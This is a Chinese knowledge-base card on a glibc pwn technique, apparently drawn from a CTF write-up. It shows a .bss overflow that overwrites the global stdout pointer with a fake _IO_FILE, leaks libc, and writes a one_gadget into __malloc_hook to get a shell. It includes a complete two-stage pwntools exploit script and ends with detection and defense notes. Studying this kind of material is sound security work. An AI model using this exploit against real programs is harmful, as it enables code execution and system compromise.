---
id: binary-pwn-heap-stdout-overflow-fake-iofile-vtable-restore-writebase-malloc-hook-onegadget
title: 溢出覆盖全局 stdout 指针指向伪造 _IO_FILE 绕过 vtable 改写检测：程序把原 _IO_file_jumps 写回伪造结构，借 _IO_write_base/_IO_write_ptr 经 _printf_chk 泄 libc 并写 __malloc_hook 为 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: stdout-overflow-fake-iofile-vtable-restore-buffer-ptr-malloc-hook
tags:
- binary
- pwn
- glibc
- io-file
- fsop
- stdout
- vtable
- printf-chk
- malloc-hook
- one-gadget
- pie
- bss-overflow
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:49:34+08:00'
  notes: 已对照原文 exp 与 main 伪代码/checksec/x20gx 截图核对 stdout 指针覆盖、vtable 写回泄漏与 __malloc_hook 写入；dedup related 对 stdout-buffer-ptr-user-lock 卡，触发方式/泄漏源/写通道不同，非同链；示例 libc 版本未标注，不设 affected_versions
url: /docs/binary/pwn/heap/binary-pwn-heap-stdout-overflow-fake-iofile-vtable-restore-writebase-malloc-hook-onegadget/
draft: false
kb_aliases:
- stdout 指针覆盖伪造 IO_FILE
- vtable 改写检测绕过
- _IO_write_base 泄漏
- _IO_write_ptr 写 malloc_hook
- 伪造 _IO_FILE 缓冲指针
- _printf_chk 字面量写
- vtable 槽回填泄漏
- IO_FILE 缓冲指针攻击
---

## 一句话结论

64 位 PIE 程序把输入读进一个紧挨着全局 `stdout` 指针（FILE*）的全局数组，且循环里会检查「vtable 是否被改、改了就用原值写回」时，不必硬刚 vtable：溢出把 `stdout` 指针改成指向输入缓冲区内的伪造 `_IO_FILE_plus`，并把伪造结构 vtable 槽留 0——程序自己会把原始 `_IO_file_jumps` 写回这个槽（既让伪造 FILE 拥有合法 vtable，又把 libc 指针放进可控内存）；接着用 `_IO_write_base`/`_IO_write_ptr` 让 `_printf_chk` 刷新出这 8 字节泄 libc，再令 `_IO_write_ptr = __malloc_hook`、`_IO_write_end = __malloc_hook + 8`，让用户可控格式串的字面量前 8 字节（one_gadget 地址）被 `memcpy` 进 `__malloc_hook`，下一次 printf/malloc 触发取 shell。

## 原理

- **结构**：`_IO_FILE` 各字段之后紧跟 vtable 指针组成 `_IO_FILE_plus`（64 位 libc 下 `sizeof(_IO_FILE)` = 0xd8，vtable 在 0xd8；`stdout`/`stdin`/`stderr` 即 `_IO_2_1_*_`，经 `_chain` 串成 `_IO_list_all` 链表）。vtable 是 `_IO_jump_t` 函数表（fread→`_IO_XSGETN`、fwrite→`_IO_XSPUTN`、fclose→`_IO_FINISH` 等，FORTIFY 版 printf 走 `_IO_XSPUTN`）。
- **64 位关键偏移**（与 exp 字段布局一致）：`_flags` 0x00、`_IO_read_ptr` 0x08、`_IO_read_end` 0x10、`_IO_read_base` 0x18、`_IO_write_base` 0x20、`_IO_write_ptr` 0x28、`_IO_write_end` 0x30、`_IO_buf_base` 0x38、`_IO_buf_end` 0x40、`_IO_save_base` 0x48、`_markers` 0x60、`_chain` 0x68、`_fileno` 0x70、`_flags2` 0x74、`_old_offset` 0x78、`_cur_column` 0x80、`_shortbuf` 0x83、`_lock` 0x88、`_offset` 0x90、`_codecvt` 0x98、`_wide_data` 0xa0、`_freeres_list` 0xa8、`_freeres_buf` 0xb0、`__pad5` 0xb8、`_mode` 0xc0、`_unused2` 0xc4、vtable 0xd8。
- **可溢出面**：程序每轮 `read(0, &buf, 1)` 逐字节读入全局数组 `aHelloWorld`（上限 511 字节，换行结束），而该数组在 .bss 中恰好位于全局 `stdout` 指针之前（pwndbg `x/20gx` 可见 `hello world` 缓冲区之后紧接 `<stdout>` 及它指向的 `_IO_2_1_stdout_` 的 libc 指针）。数组溢出能覆盖 `stdout` 指针，使其指向写在数组里的伪造 `_IO_FILE_plus`。
- **vtable 检测反被利用**：循环每轮开头取 `v3 = stdout->vtable`（源码写作 `*(_QWORD *)&stdout[1]._flags`，即 FILE 起始 +0xd8 的 vtable 槽），读完一行后再比较；不等就 `write(1, "rewrite vtable is not permitted!\n", 0x21)` 并执行 `*(_QWORD *)&v4[1]._flags = v3` 把原 vtable 写回。把伪造结构的 vtable 槽留 0 就必定触发还原：程序替我们把它记录的原始 `_IO_file_jumps` 写入 `fake + 0xd8`。结果：伪造 FILE 持有合法 vtable（可过高版本 glibc 的 vtable 白名单校验），且 libc 指针被放到已知偏移（fake+0xd8 = buf+0xf0）。
- **泄漏**：令伪造 FILE `_flags = 0xfbad2887`、`_IO_write_base = buf+0xf0`、`_IO_write_ptr = buf+0xf8`（`buf+0xf0` 正是伪造结构的 vtable 槽）、`_IO_write_end = buf+0xf0`。随后程序 `_printf_chk(1, aHelloWorld, 0xDEADBEEF)`（格式串即我们的输入；FORTIFY 的 `__printf_chk` 在 flag>0 时禁用 `%n`，所以「利用不了格式化字符串漏洞」）输出时，`_IO_new_file_xsputn` 见 `write_end > write_ptr` 不成立而走 `_IO_OVERFLOW`，`_IO_new_file_overflow(f, EOF)` 调 `_IO_do_write(f, write_base, write_ptr - write_base)` = `write(1, buf+0xf0, 8)`，把刚被程序写回的 `_IO_file_jumps` 刷到 stdout → `libc = u64(leak)`，`libc_base = libc - 0x3E82A0`。
- **任意写**：第二轮把伪造 FILE 的 `_IO_write_base = _IO_write_ptr = __malloc_hook`、`_IO_write_end = __malloc_hook + 8`，`_fileno = 1`、`_lock`/`_wide_data` 指向缓冲区内的可写假对象；同时把本轮「格式串」的前 8 字节放成 one_gadget 地址（`p64(libc_base + 0x4f322)`）+ 8 字节占位、偏移 0x10 处放 `p64(buf+0x18)` 覆写 `stdout` 指针、偏移 0x18 起放新的伪造结构。`_printf_chk` 再次以该行为格式串输出时，`_IO_new_file_xsputn` 算出 `count = _IO_write_end - _IO_write_ptr = 8`，`memcpy(write_ptr, 输出串, 8)` 把格式串字面量前 8 字节（one_gadget）写进 `__malloc_hook`。
- **触发**：exp 随后再送一行 `%s%s%s%s\n` 再进一次 `_printf_chk`，让程序/printf 路径上的 malloc 命中已被改写的 `__malloc_hook` 跳 one_gadget（原文：printf 调用时若内部出错会用到 malloc_hook，故把写目标选为它）。
- **为什么用缓冲指针而不是 vtable 槽**：新版 glibc 对 vtable 指针做合法区间校验，伪造 vtable 表会被拒；伪造 FILE 的缓冲边界/读写指针不在此校验范围内，只要 vtable 仍是原 `_IO_file_jumps`，就能用 `_IO_write_base/_IO_write_ptr` 决定「从哪刷出 / 往哪写入」。
- **注**：原文正文把泄漏与写都归为 `buf_base` 字段的作用（“buf_base 指向函数 GOT 泄漏 / 把 malloc_hook 放进 buf_base 写入”）；对照其 exp 的字段布局，实际泄漏区间来自 `_IO_write_base.._IO_write_ptr`（指向被恢复的 vtable 槽），写入落点为 `_IO_write_ptr` 所指的 `__malloc_hook`（`buf_base` 在 exp 中被设为 `base+0x201FB0` 的二进制 GOT 邻域，`buf_end = buf_base+8`）。

## 触发条件

- 64 位 PIE 程序带 FORTIFY（`_printf_chk`），输入写入全局数组/结构，且该缓冲区在内存上紧邻全局 `stdout`（FILE*）变量，可被溢出覆盖（有地址提示更好：原文第一句 `printf("... %p\n", aHelloWorld)` 直接给出输入缓冲区地址）。
- 程序会用 `printf`/`puts` 等标准输出（且是「用户可控格式串」的 `_printf_chk(1, fmt, ...)`，FORTIFY 只禁 `%n`）。
- 存在 vtable 改写检测也无妨：检测方式是「比较后把原 vtable 写回伪造结构」，可被当作回填原 `_IO_file_jumps` 的工具；若是直接拒绝/终止而不写回，则泄漏思路需换（可改指向 GOT 让 buf_base 等读）。
- 目标 libc 版本已知（原文 exp 给 libc：`_IO_file_jumps` 偏移 0x3E82A0、one_gadget 0x4f322、`__malloc_hook` 符号）。

## 利用步骤

1. 确认 protections（原文：amd64、Full RELRO、No canary、NX、PIE、FORTIFY Enabled）与 main 逻辑：先 `_printf_chk(1, "So I change the buffer location to %p\n", aHelloWorld)` 给缓冲区地址；循环逐字节读一行到 `aHelloWorld`；每轮检查 `stdout->vtable` 是否等于读入前的值，不等就报 `rewrite vtable is not permitted!` 并写回原值；然后 `_printf_chk(1, aHelloWorld, 0xDEADBEEF)`。
2. 动态确认 `aHelloWorld` 紧挨全局 `stdout`（`x/20gx <buf>`：0x10 字节后就是 `<stdout>`，内容为 `_IO_2_1_stdout_` 的 libc 地址）。计算 PIE 基址 `base = buf - 0x202010`。
3. 构造 stage-1 行：前 0x10 字节填 `p64(0xdeadbeef)*2`（让用户格式串以安全字面量开头），偏移 0x10 放 `p64(buf+0x18)` 覆盖全局 `stdout` 指针，偏移 0x18 起放 0xe0 字节的伪造 `_IO_FILE_plus`：`_flags=0xfbad2887`，`_IO_read_ptr=buf_base=base+0x201FB0`，`_IO_read_end=_IO_read_base=write_base=buf+0xf0`，`_IO_write_ptr=buf+0xf8`，`_IO_write_end=buf+0xf0`，`_IO_buf_end=buf_base+8`，`_fileno=1`，`_lock=buf+0x200`，`_offset=-1`，`_wide_data=buf+0x210`，`_mode=-1`，vtable 槽 0（等程序写回）。
4. 发送 stage-1 行 → 程序报 `rewrite vtable is not permitted!` 并把 `_IO_file_jumps` 写到 `fake+0xd8`；`_printf_chk` 刷新输出 8 字节 → `recvuntil(b'\x00\x00')` 得 `libc = u64(...)`，`libc_base = libc - 0x3E82A0`；`malloc_hook = libc_base + symbols['__malloc_hook']`。
5. 构造 stage-2 行：`p64(libc_base+0x4f322)*2` 开头（前 8 字节即将写入 hook 的 one_gadget），偏移 0x10 仍放 `p64(buf+0x18)`，偏移 0x18 起为第二份伪造 `_IO_FILE_plus`：`write_base = write_ptr = malloc_hook`、`write_end = malloc_hook+8`、`_fileno=1`、`_lock=buf+0x220`、`_wide_data=buf+0x230` 等，vtable 槽 0。发送后 `_printf_chk` 的 `xsputn` 把格式串前 8 字节 `memcpy` 到 `__malloc_hook`。
6. 再发送 `%s%s%s%s\n` 触发下一次 `_printf_chk`（进入 malloc）→ 命中 `__malloc_hook` one_gadget → shell。

## PoC

```python
from pwn import *
# 原文 exp 核心（省略 e=ELF(...)/LD_PRELOAD/gdb.attach 与 get/put 收发辅助）
# 每个 file 为 28 个 qword = 0xe0 字节的 _IO_FILE_plus（最后 qword 即 vtable 槽）

get(b'So I change the buffer location to ')
buf  = int(get(b'\n'), 16)                 # 程序泄漏的 aHelloWorld 地址（PIE 偏移 0x202010）
base = buf - 0x202010                      # PIE 基址
get(b'Have fun!')

# ---- stage 1：伪造 FILE，让 _printf_chk 刷出 write_base..write_ptr（= 被程序写回的 vtable 槽）----
file  = p64(0xfbad2887) + p64(base+0x201FB0)        # _flags, _IO_read_ptr
file += p64(buf+0xf0) + p64(buf+0xf0)               # _IO_read_end, _IO_read_base
file += p64(buf+0xf0) + p64(buf+0xf8)               # _IO_write_base, _IO_write_ptr
file += p64(buf+0xf0) + p64(base+0x201FB0)          # _IO_write_end, _IO_buf_base
file += p64(base+0x201FB0+8) + p64(0)               # _IO_buf_end, _IO_save_base
file += p64(0) + p64(0)                             # _IO_backup_base, _IO_save_end
file += p64(0) + p64(0)                             # _markers, _chain
file += p64(1) + p64(0xffffffffffffffff)            # _fileno=1, _old_offset=-1
file += p64(0) + p64(buf+0x200)                     # pad, _lock
file += p64(0xffffffffffffffff) + p64(0)            # _offset, _codecvt
file += p64(buf+0x210) + p64(0)                     # _wide_data, _freeres_list
file += p64(0) + p64(0)                             # _freeres_buf, __pad5
file += p64(0x00000000ffffffff) + p64(0)            # _mode=-1, pad
file += p64(0) + p64(0)                             # _unused2, vtable=0（等程序写回原值）
put(p64(0xdeadbeef)*2 + p64(buf+0x18) + file + b'\n')   # 偏移 0x10 处覆写全局 stdout 指针 → fake@buf+0x18

get(b'permitted!\n')
libc = u64(get(b'\x00\x00'))                        # 泄漏被写回的 _IO_file_jumps
base = libc - 0x3E82A0                             # libc 基址
malloc_hook = base + e.symbols['__malloc_hook']

# ---- stage 2：write_base=write_ptr=__malloc_hook，printf 字面量前 8 字节(one_gadget) 被 memcpy 进 hook ----
file  = p64(0xfbad2887) + p64(malloc_hook)          # _flags, _IO_read_ptr
file += p64(malloc_hook) + p64(malloc_hook)         # read_end, read_base
file += p64(malloc_hook) + p64(malloc_hook)         # write_base, write_ptr
file += p64(malloc_hook+8) + p64(base+0x201FB0)     # write_end, buf_base
file += p64(base+0x201FB0) + p64(0)                 # buf_end, save_base
file += p64(0) + p64(0)
file += p64(0) + p64(0)
file += p64(1) + p64(0xffffffffffffffff)            # _fileno=1, _old_offset=-1
file += p64(0) + p64(buf+0x220)                     # pad, _lock
file += p64(0xffffffffffffffff) + p64(0)
file += p64(buf+0x230) + p64(0)                     # _wide_data
file += p64(0) + p64(0)
file += p64(0x00000000ffffffff) + p64(0)            # _mode=-1, pad
file += p64(0) + p64(0)                             # _unused2, vtable=0
put(p64(base+0x4f322)*2 + p64(buf+0x18) + file + b'\n')  # 行首 p64(one_gadget) → 写入 __malloc_hook

put(b'%s%s%s%s\n')                                  # 再触发一次 _printf_chk → malloc → hook
p.interactive()
```

注：注释中的字段名按 64 位 `_IO_FILE` 布局与 exp 的 qword 顺序对应，原文 exp 本身未逐字段注释；`get`/`put` 为原文 exp 的收发辅助函数（`recvuntil` / `send`）。

## 变体与关联

- 同族手法：`_IO_write_base.._IO_write_ptr` 当待刷缓冲泄任意内存、`_IO_buf_base.._IO_buf_end` 让读入落到任意地址（fwrite/fread 版），见 [[binary-pwn-heap-iofile-buffer-ptr-fwrite-fread-arbitrary-rw]]；本卡是其「伪造 stdout + vtable 检测还原 + `_printf_chk` 字面量写」的利用链实例。
- 同族：覆盖 stdout 指针指向伪造 `_IO_2_1_stdout` 直接泄 libc（[[binary-pwn-heap-stdout-pointer-overwrite-fake-iofile-mmap-leak]]）。
- 变体：若 vtable 检测是「不写回直接退出」，则失去回填的 `_IO_file_jumps` 指针，需改用 `_IO_buf_base` 指向 GOT 读（原文正文所述思路）或其他已知指针作泄漏源。
- 变体：写目标可换成 `__free_hook`/`__realloc_hook` 等其它 hook；写通道也不止 `xsputn` 的 `memcpy`，`_IO_buf_base` + 读路径可把 stdin 数据读进任意地址。
- 关联：[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]（vtable 校验绕过另一路线：`_IO_str_jumps-0x8`）。

## 检测与防御

- 检测/审计：源码或反编译中出现「全局输入缓冲区紧邻 FILE* 全局变量（`stdout`/`stdin`/`stderr`）」「读入长度与缓冲区不匹配」；`_printf_chk(1, 用户输入, ...)` 这种把用户输入当格式串的调用（FORTIFY 只挡 `%n`）；自制 vtable 检查只「还原」不报错退出。
- 防御：输入缓冲区不放在 stdio 全局指针旁（或做边界检查、`fgets` 限长）；不要用用户输入做 printf 格式串（用 `"%s", buf`）；对 vtable 被改的情况应中止而不是「写回原值」；编译/链接时启用 `-D_FORTIFY_SOURCE=2` 之上的完整缓解（`-D_FORTIFY_SOURCE=3`）、glibc 升级到有 vtable 校验的版本并考虑指针保护（`__pointer_chk_guard`）；给 libc 打满 one_gadget 约束检查（one_gadget 需满足 `[rsp+0x...] == NULL` 等前置条件）以减小命中概率。
